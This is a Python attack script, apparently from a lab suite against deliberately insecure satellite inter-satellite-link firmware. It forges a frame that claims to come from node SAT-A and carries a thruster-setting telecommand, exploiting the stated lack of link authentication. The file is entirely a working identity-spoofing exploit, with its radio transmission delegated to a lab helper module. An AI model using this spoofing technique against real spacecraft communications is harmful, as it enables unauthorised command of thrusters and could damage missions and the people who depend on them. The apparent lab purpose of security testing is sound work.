#!/usr/bin/env python3
"""Attack 18: claim to be SAT-A on the ISL and be believed.

Transmit a frame whose src is SAT-A (0x0A) from a radio that is not SAT-A.
The firmware takes src at face value (isl.cpp, ATTACK 18) -- there is no
authentication on the link. Carries a SET_THRUSTER so the spoofed identity
does something observable. Radio transmit is lab-specific (_isl_rf.transmit).

Only RF: a forged src cannot be expressed over USB -- the board stamps its
own id on anything it sends.
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import (build_isl_frame, build_spp_tc,  # noqa: E402
                      ISL_NODE_SAT_A, APID_TC_SET_THRUSTER)
import _isl_rf  # noqa: E402


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--spoof-src", default="0x0A", help="id to impersonate")
    ap.add_argument("--dst", default="0x0B", help="target node id")
    args = ap.parse_args()

    inner = build_spp_tc(APID_TC_SET_THRUSTER, bytes([0x00, 0xFA, 0x19]))
    frame = build_isl_frame(src=int(args.spoof_src, 0), dst=int(args.dst, 0),
                            ttl=4, counter=0x18, flags=0,
                            hops=[int(args.spoof_src, 0)], spp=inner)
    _isl_rf.transmit(frame)
    print(f"[+] transmitted frame claiming src {args.spoof_src} ({len(frame)} B)")
    print("[*] confirm: the target treats it as {} and acts on it".format(
        "SAT-A" if int(args.spoof_src, 0) == ISL_NODE_SAT_A else args.spoof_src))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
